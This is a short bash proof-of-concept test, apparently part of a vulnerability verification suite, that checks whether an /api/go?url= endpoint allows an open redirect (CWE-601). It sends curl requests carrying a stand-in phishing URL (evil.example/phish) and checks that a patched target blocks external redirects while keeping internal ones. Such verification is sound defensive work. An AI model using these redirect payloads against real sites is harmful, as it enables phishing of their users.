#!/usr/bin/env bash
# BONUS - Open redirect (CWE-601). /go?url= redirige a dominios externos.
POC_ID=B02; source "$(dirname "$0")/lib.sh"
LOC="$(curl -s -o /dev/null -w '%{redirect_url}' "$BASE/api/go?url=https://evil.example/phish")"
CODE="$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/go?url=https://evil.example/phish")"
INT="$(curl -s -o /dev/null -w '%{redirect_url}|%{http_code}' "$BASE/api/go?url=/panel")"
record "GET /api/go?url=https://evil.example/phish -> Location, code" "$LOC | $CODE"
record "GET /api/go?url=/panel (interno)" "$INT"
if [ "$TARGET" = vulnerable ]; then
  [ "$LOC" = "https://evil.example/phish" ] && pass "redireccion abierta a dominio externo" || fail "no redirigio afuera"
else
  [ "$LOC" = "https://evil.example/phish" ] && fail "aun redirige afuera"
  echo "$INT" | grep -q "/panel" && pass "externo bloqueado, interno (/panel) permitido" || fail "se rompio la redireccion interna"
fi
